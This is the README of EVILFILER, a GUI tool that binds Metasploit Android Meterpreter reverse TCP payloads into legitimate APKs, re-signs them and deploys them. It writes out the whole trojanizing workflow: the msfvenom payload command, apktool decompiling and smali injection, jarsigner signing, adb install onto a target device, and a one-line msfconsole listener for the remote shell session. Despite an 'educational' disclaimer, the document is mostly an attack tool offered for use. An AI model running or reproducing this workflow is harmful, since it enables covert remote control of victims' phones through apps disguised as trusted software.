# EVILFILER 🔥

<div align="center">

**Advanced Android Payload Injection & APK Binding Tool**

*A powerful GUI application for penetration testing and security research*

![Platform](https://img.shields.io/badge/Platform-Linux%20%7C%20Windows-blue)
![Python](https://img.shields.io/badge/Python-3.8%2B-green)
![License](https://img.shields.io/badge/License-Educational-orange)
![Status](https://img.shields.io/badge/Status-Active-success)

</div>

---

## ⚠️ DISCLAIMER

**FOR EDUCATIONAL PURPOSES ONLY**

This tool is developed for security research, penetration testing, and educational purposes. The developer is not responsible for any misuse or damage caused by this program. Use responsibly and only on systems you own or have explicit permission to test.

---

## 📋 Table of Contents

- [Overview](#-overview)
- [Features](#-features)
- [Screenshots](#-screenshots)
- [Installation](#-installation)
- [Usage Guide](#-usage-guide)
- [System Requirements](#-system-requirements)
- [Platform Support](#-platform-support)
- [Workflow](#-workflow)
- [Troubleshooting](#-troubleshooting)
- [Contributing](#-contributing)
- [Credits](#-credits)
- [License](#-license)

---

## 🎯 Overview

**EVILFILER** is a professional-grade GUI application designed for Android penetration testing. It streamlines the process of creating, injecting, and signing Android payloads with a sleek cyberpunk-themed interface. Built with PySide6, it provides a user-friendly experience for security researchers and ethical hackers.

### What does it do?

1. **Generates** reverse TCP payloads using Metasploit Framework
2. **Binds** payloads into legitimate Android applications
3. **Signs** APKs with custom keystores for installation
4. **Automates** the entire APK backdooring workflow
5. **Provides** real-time logging and progress tracking

---

## ✨ Features

### 🔧 Core Functionality

- **Automated Requirements Check**: Verifies and installs msfconsole, msfvenom, apktool
- **Network Auto-Detection**: Automatically detects local IP and available ports
- **Payload Generation**: Creates Android Meterpreter reverse TCP payloads
- **APK Binding**: Seamlessly injects payloads into legitimate Android apps
- **APK Signing**: Signs bound APKs with jarsigner for installation
- **Cross-Platform**: Works on Linux, Windows, and macOS

### 🎨 User Interface

- **Cyberpunk Theme**: Sleek dark interface with neon cyan/green accents
- **Real-time Logging**: Color-coded console output with filtering
- **Progress Tracking**: Visual progress bars and status indicators
- **Animated Spinner**: Loading indicator during long operations
- **Panel System**: Organized workflow with collapsible panels
- **Responsive Design**: Adaptive layout with splitter for custom sizing

### 🚀 Advanced Features

- **Multi-threaded Operations**: Non-blocking command execution
- **Build Directory Management**: Organized workspace structure
- **Payload Injection**: Smali code injection into APK launch activities
- **Keystore Management**: Automatic keystore generation and reuse
- **Signature Verification**: Post-signing APK verification
- **File Browser Integration**: Easy APK selection via file dialogs

---

## 📸 Screenshots

### Main Interface
```
┌─────────────────────────────────────────────────────────────┐
│  EVILFILER                                                  │
├─────────────────────────────────────────────────────────────┤
│                                                             │
│  🔍 Requirements Check    📡 Network Config                │
│  📦 Payload Build        🔗 APK Binding                     │
│  🔐 APK Signing                                            │
│                                                             │
│  [Real-time logs with color-coded output]                  │
│                                                             │
├─────────────────────────────────────────────────────────────┤
│ ⠋ 🌐 IP: 192.168.1.100  🔌 PORT: 4444  📁 Payload: Built  │
│    ⚡ Built by: Mr-AshishKSingh | ⚠️ Educational Purpose   │
└─────────────────────────────────────────────────────────────┘
```

---

## 🔧 Installation

### Prerequisites

**Linux (Debian/Ubuntu/Kali)**
```bash
sudo apt update
sudo apt install -y python3 python3-pip python3-venv git
```

**Windows**
- Install [Python 3.8+](https://www.python.org/downloads/) (check "Add to PATH")
- See [WINDOWS_SETUP.md](WINDOWS_SETUP.md) for detailed instructions

### Quick Start

1. **Clone the repository**
```bash
git clone https://github.com/yourusername/evilfiler.git
cd evilfiler
```

2. **Create virtual environment**
```bash
python3 -m venv venv
source venv/bin/activate  # Linux/Mac
# OR
venv\Scripts\activate  # Windows
```

3. **Install dependencies**
```bash
pip install PySide6
```

4. **Run the application**
```bash
python main.py
```

---

## 📖 Usage Guide

### Step 1: Check Requirements

Click **"Check Requirements"** to verify/install:
- Metasploit Framework (msfconsole, msfvenom)
- Apktool (for APK decompilation/recompilation)
- Java JDK (for jarsigner)

*On Linux, you'll be prompted for your sudo password.*

### Step 2: Configure Network

**Auto Detection** (Recommended):
- Click **"Auto Analyze"** to detect your IP and open port

**Manual Configuration**:
- Enter your local IP address (e.g., 192.168.1.100)
- Enter listening port (e.g., 4444)
- Click **"Confirm Network Config"**

### Step 3: Select Target APK

Click **"Select Original APK"** and choose a legitimate Android application to inject the payload into.

### Step 4: Build Payload

1. Enter a payload name (default: `evil_payload.apk`)
2. Click **"Start Building Payload"**
3. Wait for msfvenom to generate the reverse TCP payload

### Step 5: Bind Payload

Click **"Start Binding"** to:
- Decompile both APKs (original + payload)
- Copy payload smali files
- Inject payload code into main activity
- Recompile the merged APK

### Step 6: Sign APK

Click **"Start Signing"** to:
- Generate keystore (first time only)
- Sign APK with jarsigner
- Verify signature
- Output: `merged_payload-signed.apk`

### Step 7: Deploy

Install the signed APK on target Android device:
```bash
adb install ~/Desktop/EVILFILER_BUILD/merged_payload-signed.apk
```

Set up Metasploit listener:
```bash
msfconsole -q -x "use exploit/multi/handler; set payload android/meterpreter/reverse_tcp; set LHOST <YOUR_IP>; set LPORT <YOUR_PORT>; exploit"
```

---

## 💻 System Requirements

### Minimum Requirements
- **OS**: Linux (kernel 4.0+), Windows 10+, macOS 10.14+
- **CPU**: Dual-core processor
- **RAM**: 2GB minimum, 4GB recommended
- **Storage**: 500MB free space
- **Python**: 3.8 or higher

### Required Tools
- **Metasploit Framework**: Payload generation
- **Apktool**: APK decompilation/recompilation
- **Java JDK**: APK signing (jarsigner)

---

## 🌐 Platform Support

| Feature | Linux | Windows | macOS |
|---------|-------|---------|-------|
| Requirements Check | ✅ Auto-install | ⚠️ Manual | ✅ Brew |
| Payload Generation | ✅ | ✅ | ✅ |
| APK Binding | ✅ | ✅ | ✅ |
| APK Signing | ✅ | ✅ | ✅ |
| Network Detection | ✅ `ip a` | ✅ `ipconfig` | ✅ `ifconfig` |
| GUI Theme | ✅ | ✅ | ✅ |

**Legend**: ✅ Fully Supported | ⚠️ Partial Support | ❌ Not Supported

---

## 🔄 Workflow

```mermaid
graph TD
    A[Start EVILFILER] --> B[Check Requirements]
    B --> C[Configure Network]
    C --> D[Select Original APK]
    D --> E[Build Payload]
    E --> F[Bind Payload to APK]
    F --> G[Sign APK]
    G --> H[Deploy to Device]
    H --> I[Start Metasploit Listener]
    I --> J[Gain Meterpreter Session]
```

### Internal Process

1. **Payload Build**: `msfvenom -p android/meterpreter/reverse_tcp LHOST=X LPORT=Y -o payload.apk`
2. **Decompilation**: `apktool d original.apk` + `apktool d payload.apk`
3. **Injection**: Copy smali + inject onCreate code
4. **Recompilation**: `apktool b merged_app -o merged.apk`
5. **Signing**: `jarsigner -signedjar signed.apk merged.apk`
6. **Verification**: `jarsigner -verify signed.apk`

---

## 🐛 Troubleshooting

### Common Issues

**"Command not found: msfvenom"**
- Install Metasploit Framework
- Add to PATH: `/opt/metasploit-framework/bin`

**"Apktool not found"**
- Linux: `sudo apt install apktool`
- Windows: Download from [official site](https://ibotpeaches.github.io/Apktool/)

**"Failed to sign APK"**
- Ensure Java JDK is installed (not just JRE)
- Check: `jarsigner -help`

**"QTimer errors"**
- Outdated PySide6: `pip install --upgrade PySide6`

**"Permission denied"**
- Linux: Provide sudo password when prompted
- Windows: Run as Administrator (first time only)

**"APK not installing"**
- Enable "Install from Unknown Sources" on Android
- Check signature: `jarsigner -verify -verbose signed.apk`

### Debug Mode

Add `-v` flag for verbose logging:
```bash
python main.py -v
```

---

## 🤝 Contributing

Contributions are welcome! Please follow these guidelines:

1. Fork the repository
2. Create a feature branch: `git checkout -b feature-name`
3. Commit changes: `git commit -m "Add feature"`
4. Push to branch: `git push origin feature-name`
5. Submit a Pull Request

### Development Setup
```bash
git clone https://github.com/yourusername/evilfiler.git
cd evilfiler
python -m venv venv
source venv/bin/activate
pip install -r requirements.txt
python main.py
```

---

## 👤 Credits

**Developer**: [Mr-AshishKSingh](https://github.com/Mr-AshishKSingh)

### Technologies Used
- **PySide6**: Qt for Python GUI framework
- **Metasploit Framework**: Payload generation
- **Apktool**: APK manipulation
- **Python 3**: Core application logic

### Inspiration
Built for the cybersecurity community to facilitate Android penetration testing and security research.

---

## 📄 License

This project is released under the **Educational License**.

### Terms of Use
- ✅ Use for learning and security research
- ✅ Use on systems you own or have permission to test
- ✅ Modify and distribute with attribution
- ❌ Use for malicious purposes
- ❌ Commercial use without permission
- ❌ Unauthorized system access

**By using this tool, you agree to take full responsibility for your actions.**

---

## 📞 Support

- **Issues**: [GitHub Issues](https://github.com/yourusername/evilfiler/issues)
- **Documentation**: [Wiki](https://github.com/yourusername/evilfiler/wiki)
- **Windows Setup**: [WINDOWS_SETUP.md](WINDOWS_SETUP.md)

---

## 🎓 Educational Resources

- [OWASP Mobile Security](https://owasp.org/www-project-mobile-security/)
- [Metasploit Unleashed](https://www.offensive-security.com/metasploit-unleashed/)
- [Android Security](https://source.android.com/security)

---

<div align="center">

**⚡ Built by Mr-AshishKSingh**

**⚠️ For Educational Purposes Only**

*Stay Ethical. Stay Curious. Stay Secure.*

</div>
